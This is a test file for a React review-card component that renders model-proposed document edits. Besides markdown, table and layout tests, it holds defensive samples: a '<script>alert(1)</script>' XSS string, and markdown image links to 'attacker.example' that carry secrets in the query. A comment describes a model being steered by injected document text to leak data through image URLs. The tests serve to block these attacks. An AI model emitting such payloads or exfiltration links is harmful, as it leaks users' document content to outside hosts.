// Rendering of the review card component. Tested directly rather than via NewBlockNode.decorate(),
// which needs an editor update context unrelated to how the content renders.
import { afterEach, describe, expect, it } from 'vitest'
import { act } from 'react'
import { createRoot } from 'react-dom/client'
import { NewBlock } from '../src/nodes.js'

;(globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }).IS_REACT_ACT_ENVIRONMENT = true

type Props = Parameters<typeof NewBlock>[0]

function render(oldText: string, newText: string, extra: Partial<Props> = {}): HTMLElement {
  const host = document.createElement('div')
  document.body.appendChild(host)
  act(() => createRoot(host).render(<NewBlock diffId="d1" oldText={oldText} newText={newText} {...extra} />))
  return host
}

async function renderAsync(oldText: string, newText: string, extra: Partial<Props> = {}): Promise<HTMLElement> {
  const host = document.createElement('div')
  document.body.appendChild(host)
  const root = createRoot(host)
  await act(async () => {
    root.render(<NewBlock diffId="d1" oldText={oldText} newText={newText} {...extra} />)
  })
  return host
}

afterEach(() => {
  document.body.innerHTML = ''
})

// Minimal inline markdown, rendered as React elements: no innerHTML, so model output cannot inject markup.
describe('minimal markdown in the new text', () => {
  it('renders **bold** as <strong> and hides the markers', () => {
    const host = render('An old line', '1. **Schedule controls**: set up a schedule team.')
    expect(host.querySelector('strong')?.textContent).toBe('Schedule controls')
    expect(host.textContent).not.toContain('**')
  })

  it('strips leading # and list markers and expresses them as classes', () => {
    const host = render('An old line', '#### 8.1.1 Safety targets\n- Zero serious incidents')
    expect(host.textContent).not.toContain('####')
    expect(host.textContent).toContain('8.1.1 Safety targets')
    expect(host.querySelector('.rl-nb-line.h4')).toBeTruthy()
    expect(host.querySelector('.rl-nb-line.li')).toBeTruthy()
  })

  it('renders `inline code` as <code> and leaves other markup as typed', () => {
    const host = render('An old line', 'Check with `ISO 9001`, ~~strikethrough~~ is not parsed')
    expect(host.querySelector('code')?.textContent).toBe('ISO 9001')
    expect(host.textContent).toContain('~~strikethrough~~')
  })

  it('shows raw HTML such as <script> as text and never adds it to the DOM', () => {
    const host = render('An old line', 'Normal text <script>alert(1)</script> end')
    expect(host.querySelector('script')).toBeNull()
    expect(host.textContent).toContain('<script>alert(1)</script>')
  })
})

describe('card layout', () => {
  it('old band above, new band below', () => {
    const host = render('### 3.3 Budget plan\n- Monthly budget needs', '### 3.3 Budget plan\n- **Monthly**: costs per phase')
    const del = host.querySelector('.rl-nb-band.del')
    const add = host.querySelector('.rl-nb-band.add')
    expect(del).toBeTruthy()
    expect(add).toBeTruthy()
    expect(del!.compareDocumentPosition(add!) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy()
    expect(del!.textContent).toContain('Monthly budget needs')
    expect(add!.querySelector('strong')?.textContent).toBe('Monthly')
  })

  it('the − and + signs appear on the first line of each band only', () => {
    const host = render('old one\nold two\nold three', 'new one\nnew two')
    const signs = [...host.querySelectorAll('.rl-nb-sign')].map((e) => e.textContent).filter(Boolean)
    expect(signs).toEqual(['−', '+'])
  })

  it('the action row comes before the bands', () => {
    const host = render('old', 'new')
    const acts = host.querySelector('.rl-nb-actions')!
    const del = host.querySelector('.rl-nb-band.del')!
    expect(acts.compareDocumentPosition(del) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy()
    expect([...acts.querySelectorAll('button')].map((b) => b.textContent)).toEqual(['Accept', 'Reject'])
  })

  it('an insert padded with blank lines puts the + sign on its first text line, with no empty lines around it', () => {
    const host = render('', '\n\nThen run `init`.\n\n')
    const lines = [...host.querySelectorAll('.rl-nb-band.add .rl-nb-line')]
    expect(lines).toHaveLength(1)
    expect(lines[0]!.querySelector('.rl-nb-sign')!.textContent).toBe('+')
    expect(lines[0]!.textContent).toContain('Then run')
  })

  it('keeps blank lines between paragraphs inside the new text', () => {
    const host = render('', '## Privacy\n\nNotes are encrypted.')
    expect(host.querySelectorAll('.rl-nb-band.add .rl-nb-line')).toHaveLength(3)
  })

  it('no old text (pure insert) means no empty old band', () => {
    const host = render('', 'Only new content')
    expect(host.querySelector('.rl-nb-band.del')).toBeFalsy()
    expect(host.querySelector('.rl-nb-band.add')).toBeTruthy()
  })
})

// Old and new bands share one renderer so both halves of a change look alike.
describe('structured blocks inside a card', () => {
  it('shows a mermaid fence as code text, not as three source lines', () => {
    const host = render('', '```mermaid\nflowchart TB\n  A-->B\n```')
    const add = host.querySelector('.rl-nb-band.add')!
    expect(add.querySelector('pre.rl-nb-code')?.textContent).toBe('flowchart TB\n  A-->B')
    expect(add.textContent).not.toContain('```')
  })

  it('renders another fence (text art) as a monospace block with its line breaks', () => {
    const host = render('', '```text\n┌──────┐\n│ Portal │\n└──────┘\n```')
    const add = host.querySelector('.rl-nb-band.add')!
    expect(add.querySelector('pre.rl-nb-code')?.textContent).toBe('┌──────┐\n│ Portal │\n└──────┘')
    expect(add.textContent).not.toContain('```')
  })

  it('renders a markdown table as a real <table> without the alignment row', () => {
    const host = render('', '| Role | Count |\n| :--: | --- |\n| Lead | 1 |\n| Member | 3 |')
    const table = host.querySelector('.rl-nb-band.add table')!
    expect(table).toBeTruthy()
    expect([...table.querySelectorAll('th')].map((e) => e.textContent)).toEqual(['Role', 'Count'])
    expect([...table.querySelectorAll('tbody tr')].map((tr) => [...tr.querySelectorAll('td')].map((td) => td.textContent))).toEqual([
      ['Lead', '1'],
      ['Member', '3'],
    ])
    expect(host.textContent).not.toContain('---')
  })

  it('renders a table in the old band too', () => {
    const host = render('| Role | Count |\n| --- | --- |\n| Lead | 1 |', '| Role | Count |\n| --- | --- |\n| Lead | 2 |')
    expect(host.querySelector('.rl-nb-band.del table')).toBeTruthy()
    expect(host.querySelector('.rl-nb-band.add table')).toBeTruthy()
  })

  it('lines around a table still render line by line', () => {
    const host = render('', '**Staffing** is as follows:\n\n| Role | Count |\n| --- | --- |\n| Lead | 1 |\n\nThis is the final plan.')
    const add = host.querySelector('.rl-nb-band.add')!
    expect(add.querySelector('strong')?.textContent).toBe('Staffing')
    expect(add.querySelector('table')).toBeTruthy()
    expect(add.textContent).toContain('This is the final plan.')
  })

  it('structured blocks do not push the signs off the first line', () => {
    const host = render('| a | b |\n| --- | --- |\n| 1 | 2 |', '```mermaid\nflowchart TB\n  A-->B\n```')
    const signs = [...host.querySelectorAll('.rl-nb-sign')].map((e) => e.textContent).filter(Boolean)
    expect(signs).toEqual(['−', '+'])
  })
})

// The original image in the document is hidden while the card shows, so the card must show it.
describe('images inside a card', () => {
  const resolveImage = async (src: string): Promise<string> => `https://example.com/${src}`

  it('renders an image in the new text as <img> through the resolver', async () => {
    const host = await renderAsync('', '![Figure 4-1 Team structure](fig01.png)', { resolveImage })
    const img = host.querySelector('.rl-nb-band.add img') as HTMLImageElement | null
    expect(img).toBeTruthy()
    expect(img!.getAttribute('src')).toBe('https://example.com/fig01.png')
    expect(img!.getAttribute('alt')).toBe('Figure 4-1 Team structure')
    expect(host.textContent).not.toContain('![')
  })

  it('renders an image in the old band too', async () => {
    const host = await renderAsync('![Old figure](old.png)', '![New figure](new.png)', { resolveImage })
    expect(host.querySelector('.rl-nb-band.del img')?.getAttribute('alt')).toBe('Old figure')
    expect(host.querySelector('.rl-nb-band.add img')?.getAttribute('alt')).toBe('New figure')
  })

  it('falls back to the raw src without a resolver', async () => {
    const host = await renderAsync('', '![Sketch](fig01.png)')
    expect(host.querySelector('img')?.getAttribute('src')).toBe('fig01.png')
  })

  it('falls back to the raw src when the resolver rejects', async () => {
    const host = await renderAsync('', '![Sketch](fig01.png)', { resolveImage: async () => { throw new Error('offline') } })
    expect(host.querySelector('img')?.getAttribute('src')).toBe('fig01.png')
  })

  // A proposal comes from a model, possibly steered by text in the document: showing the card must not
  // make the browser fetch a URL the model chose (e.g. one carrying document text in its query).
  it('does not load an absolute URL without a resolver; shows it as text', async () => {
    for (const src of ['https://attacker.example/p?d=secret', '//attacker.example/p', 'data:image/svg+xml,<svg/>', 'HTTP://x.example/a.png']) {
      const host = await renderAsync('', `![leak](${src})`)
      expect(host.querySelector('img'), src).toBeNull()
      expect(host.textContent).toContain(src)
      host.remove()
    }
  })

  it('does not fall back to an absolute URL when the resolver rejects', async () => {
    const host = await renderAsync('', '![leak](https://attacker.example/p)', { resolveImage: async () => { throw new Error('refused') } })
    expect(host.querySelector('img')).toBeNull()
  })

  it('a resolver may still return an absolute URL for any src', async () => {
    const host = await renderAsync('', '![ok](https://cdn.example/a.png)', { resolveImage: async (src) => src })
    expect(host.querySelector('img')?.getAttribute('src')).toBe('https://cdn.example/a.png')
  })

  it('keeps text and image on the same line in order', async () => {
    const host = await renderAsync('', 'As ![sketch](a.png) shows.', { resolveImage: async (src) => `x://${src}` })
    const add = host.querySelector('.rl-nb-band.add')!
    expect(add.querySelector('img')?.getAttribute('src')).toBe('x://a.png')
    expect(add.textContent).toContain('As')
    expect(add.textContent).toContain('shows.')
    expect(add.textContent).not.toContain('](')
  })
})
